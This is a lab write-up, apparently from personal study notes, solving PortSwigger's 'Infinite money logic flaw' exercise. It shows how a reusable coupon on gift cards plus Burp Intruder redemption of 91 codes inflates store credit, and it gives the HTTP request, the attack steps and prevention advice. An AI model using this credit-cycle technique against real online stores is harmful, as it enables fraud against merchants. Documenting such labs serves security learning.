# Lab 10 — Infinite money logic flaw

![Status](https://img.shields.io/badge/Status-Solved-2ea043?style=flat-square)
![Platform](https://img.shields.io/badge/Platform-PortSwigger%20Academy-ff6633?style=flat-square)
![Category](https://img.shields.io/badge/Category-Business%20Logic-0d9488?style=flat-square)
![Difficulty](https://img.shields.io/badge/Difficulty-Practitioner-d29922?style=flat-square)

[Italiano](../../business-logic/10-infinite-money-logic-flaw.md) · **English** · [Module index](README.md) · [Main index](../../README.en.md) · [Cheatsheet](../cheatsheets/)

| Field | Detail |
| :--- | :--- |
| **Status** | Solved |
| **Difficulty** | Practitioner |
| **Time spent** | 5 min (spotted in 30 s; slowed by Community Intruder) |
| **Session note** | Reusable `SIGNUP30` coupon on gift cards; 91 codes via Intruder |
| **Tool** | Burp Suite Community (Intruder — Sniper) |
| **Class** | Business Logic Flaw / Credit Cycle Abuse (CWE-840) |

## 📌 Summary

The `SIGNUP30` welcome coupon (30% off) can be reused on every order,
including gift card purchases. Buying discounted gift cards and
redeeming them at full face value via Burp Intruder grows store credit
until it covers `Lightweight "l33t" Leather Jacket` (`$935.90` total
with `SIGNUP30`, `-$401.10`).

## 🔍 Mechanism & Attack

- **Observation:** `SIGNUP30` is not single-use and discounts gift
  cards while redemption still credits their full nominal value.
- **Setup:** repeatedly purchased gift cards with `SIGNUP30`, loaded
  91 codes into Burp Intruder (*Sniper* attack, *Simple list*) against
  `POST /gift-card`, and redeemed until reaching the target balance.

```http
POST /gift-card HTTP/2
Host: <lab-id>.web-security-academy.net
Cookie: session=<session-cookie>
Content-Type: application/x-www-form-urlencoded

csrf=<csrf-token>&gift-card=<gift-card-code>

# Flow:
# 1. Buy gift cards with the SIGNUP30 coupon applied
# 2. Load the code list into Intruder (Sniper -> Simple list)
# 3. Redeem until reaching $935.90 ($1337.00 - $401.10 SIGNUP30)
```

## 🔧 Prevention & VDP Notes

- Exclude gift cards from promo discounts, enforce single-use coupon
  redemption per account server-side, and track paid vs. credited
  value on the ledger.
